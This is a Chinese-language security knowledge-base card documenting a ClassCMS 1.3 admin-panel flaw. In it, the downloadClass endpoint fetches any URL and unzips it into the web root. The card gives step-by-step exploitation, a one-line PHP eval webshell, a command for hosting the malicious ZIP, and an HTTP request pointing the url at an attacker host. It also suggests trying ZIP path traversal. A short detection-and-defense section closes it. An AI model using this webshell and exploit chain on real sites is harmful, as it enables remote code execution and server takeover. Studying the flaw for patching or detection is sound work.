---
id: web-generic-file-upload-classcms-13-downloadclass-unfiltered-url-zip
title: ClassCMS 1.3 后台应用商店 downloadClass：url 直传远程 ZIP 下载解压到 /class/<classhash>/ 得 WebShell（无域名白名单）
type: scenario
domain: web
path: web/generic/file-upload
technique: classcms-13-downloadclass-unfiltered-url-zip-extract
tags:
- php
- classcms
- cms
- file-upload
- zip
- curl
- webshell
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: ClassCMS 1.3
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:20:24+08:00'
  notes: 已对照原文图01-31核对：downloadClass 的 url 直取 、download() 无 host 校验、unzip 直接 extractTo class/<classhash>/、refresh 报安装包格式错误但文件已落盘、访问 /class/test123/1.php 执行 phpinfo 均已由图验证。修正『图片马』表述为 ZIP 内一句话木马；按标题设置受影响版本 ClassCMS 1.3。与既有 allowlist 多@绕过卡同入口不同版本/触发（本卡无白名单），append_scenario 成立。未验证点：ZIP 条目 ../ 穿越原文未测试。
url: /docs/web/generic/file-upload/web-generic-file-upload-classcms-13-downloadclass-unfiltered-url-zip/
draft: false
kb_aliases:
- ClassCMS 1.3 自解压任意文件上传
- ClassCMS downloadClass getshell
- url 直传远程 zip
- classhash 目录名
- 应用商店下载解压 webshell
---

## 一句话结论

ClassCMS 1.3 后台「应用商店 → 下载应用」的 `downloadClass` 接口把请求里的 `url` 直接交给 curl 下载、再原样解压到 web 根下的 `class/<classhash>/` 目录；该版本没有任何域名白名单或包内容过滤，管理员会话下一句 `classhash=<目录名>&url=http://<攻击者>/1.zip`，ZIP 内的 `1.php` 就会落到 `/class/<目录名>/1.php`，访问即执行任意 PHP（原文为 ZIP 内一句话木马 getshell 链）。

## 原理

- **入口与路由**：`index.php` 引入 `class/cms/cms.php` 并以 `ClassCMS_init()` 启动；路由规则为「文件:方法:参数」，后台请求 `POST /index.php/admin/?do=shop:downloadClass&ajax=1` 定位到 `class/shop/shop.php` 的 `downloadClass()`。
- **参数处理**：`classhash` 先过 `is_hash()`：`preg_match('/^[A-Za-z]{1}[A-Za-z0-9_]{0,31}$/', $hash)`，限定字母开头、只含字母数字下划线，因此它可安全用作目录名；`url` 直接取 `$_POST['url']`，**没有针对 host/协议的校验**（这是 1.3 与后续版本的关键差异）。
- **下载**：`download($url, $classfile)` 用 `curl_init` + `CURLOPT_URL=$url` + `CURLOPT_FILE=<缓存文件>` 把远程响应写入 `cache/shop/<md5(classhash.time())>.class`，超时 10/300 秒，`http_code >= 300` 时删除临时文件；`CURLOPT_SSL_VERIFYPEER/HOST` 为 false。
- **解压**：`unzip($classfile, $classdir)` 在 `ZipArchive` 存在时 `$zip->extractTo($dest_dir)`（否则 `zip_open`/`zip_read` 逐条写文件），`$dest_dir` 为 `classDir($classhash)`，即 web 根下 `class/<classhash>/`。ZIP 内任意文件名（包括 `.php`）被原样还原，没有扩展名白名单、没有内容检测、也不在解压前做包结构校验。
- **为什么响应是「安装包格式错误」**：解压后 `refresh($classhash)` 会检查 `is_file(classDir($classhash).$classhash.'.php')`——只有安装包根目录存在与 classhash 同名的 `<hash>.php` 才算合法应用；原文的 `1.php` 不满足该条件，`refresh` 返回 false，接口回显「安装包格式错误,请重试」，但此时文件已经解压落盘，该回显反而成为「解压已成功」的侧信道。
- **为什么能执行**：`class/` 目录位于站点根下（原文 `C:\phpStudy\WWW\class\test123\1.php`），nginx+PHP 直接解析；文件内容是 `<?php eval($_REQUEST[1]);?>`，请求时任意代码执行。

## 触发条件

- 已取得 ClassCMS 后台管理员会话（`do=shop:downloadClass` 在后台）。
- PHP 环境启用 curl 与 zip 扩展（原文 PHP 5.6.27），`class/` 目录可写且位于 web 根内、PHP 可解析。
- `classhash` 未被已有应用占用（`C('cms:class:get',$classhash)` 为空），且符合 `is_hash()` 正则。
- 攻击者服务器可被目标访问，用于托管恶意 ZIP。

## 利用步骤

1. 登录后台，进入「应用商店」，任选应用点「下载」并抓包：第一个请求 `POST /index.php/admin/?do=shop:index&ajax=1&action=fileurl&from=install`，body 携带 `classhash=<应用标识>&version=1.0&csrf=<值>`。
2. 抓第二个请求 `POST /index.php/admin/?do=shop:downloadClass&ajax=1`，body 中 `url` 为 `classcms.com` 官方下载地址的 URL 编码串；将其替换为攻击者 ZIP 的地址。
3. 把 `classhash` 改成不重复的新目录名（如 `test123`，会作为 `class/test123/` 目录名），`csrf` 保持原值。
4. 服务端 curl 拉取 ZIP → 解压到 `class/test123/`，响应「安装包格式错误,请重试」即表示已下载解压。
5. 访问 `http://target/class/test123/1.php?1=phpinfo();` 执行；换成 `eval($_POST[x])` 等即得 WebShell。

## PoC

恶意 ZIP 内只需一个 `1.php`：

```php
<?php eval($_REQUEST[1]);?>
```

本地托管（原文用 Python）：

```bash
python3 -m http.server 8889
```

下载请求：

```http
POST /index.php/admin/?do=shop:downloadClass&ajax=1 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Cookie: PHPSESSID=<管理员会话>; csrf_xxx=<token>; ...

classhash=test123&url=http://<attacker>:8889/1.zip&csrf=<token>
```

响应 `{"msg":"安装包格式错误,请重试","error":1}` 后访问：

```
http://target/class/test123/1.php?1=phpinfo();
```

## 变体与关联

- 后续版本在 `download()` 中加入了 `parse_url()` host 白名单，此时可直接打 URL 解析差异/多 `@` 绕过把请求指向攻击者（见既有卡 `web-generic-file-upload-classcms-downloadclass-url-allowlist-zip-webshell`）；本卡是其无白名单的 1.3 版本形态，触发更直接。
- ZIP 条目名若含 `../` 可进一步测试解压路径穿越（`ZipArchive::extractTo` 对部分版本可穿越），原文未验证；`classhash` 目录名可控但不允许 `/` 和 `.`，不能直接用于穿越。
- 同类的「远程下载 ZIP + 解压到 web 目录」链也出现在各类 CMS 插件/模板安装功能（如 thinkphp/emlog/mcms 等安装包卡），共同点是解压前不校验扩展名与包结构。

## 检测与防御

- 下载源使用完整 URL 白名单（不是仅比较 host），禁止用户可控的任意地址；校验与请求使用同一解析器。
- ZIP 先解压到非 Web 目录，校验包结构与文件类型（禁止 `.php` 等可执行扩展）后再安装到 class 目录；`class/` 目录禁止脚本解析。
- 检测：后台 `downloadClass` 请求的 `url` 指向非官方域名/内网 IP；`cache/shop/` 出现临时 `.class` 文件后 `class/<hash>/` 下新增 PHP；访问 `/class/<随机名>/*.php` 的请求。

## 参考验证要点

- 原文图 25：`shop.php` 的 `downloadClass()`，`$url=$_POST['url']` 后直接 `C('this:download',$url,$classfile)`，未见 host 校验。
- 原文图 26：`download()` 仅设置 `CURLOPT_URL` 与超时，未做 URL 过滤。
- 原文图 27：`unzip()` 用 `ZipArchive::extractTo($dest_dir)` / `zip_read` 解压，无扩展名/内容过滤。
- 原文图 28：`refresh()` 检查 `<classhash>.php` 是否存在，解释「安装包格式错误」回显但仍已解压。
- 原文图 17/24/31：替换 `url=http://192.168.150.1:8889/1.zip` 后返回「安装包格式错误」；图 19/20：`class/test123/1.php` 落盘并执行 phpinfo。
- 原文环境 ClassCMS 1.3 / PHP 5.6.27 / nginx 1.11.5；原文未给出明确受影响版本区间，版本号来自安装页与后台应用列表。
